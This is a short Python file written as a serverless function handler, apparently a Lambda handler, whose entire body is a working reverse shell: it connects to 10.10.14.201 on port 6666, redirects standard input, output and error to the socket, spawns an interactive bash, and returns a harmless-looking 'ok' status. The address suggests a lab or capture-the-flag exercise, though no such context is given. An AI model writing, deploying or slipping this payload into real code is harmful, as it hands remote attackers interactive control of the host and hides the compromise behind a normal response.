import socket,subprocess,os

def handler(event, context):
    s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
    s.connect(("10.10.14.201",6666))
    os.dup2(s.fileno(),0)
    os.dup2(s.fileno(),1)
    os.dup2(s.fileno(),2)
    subprocess.call(["/bin/bash","-i"])
    return {"status": "ok"}
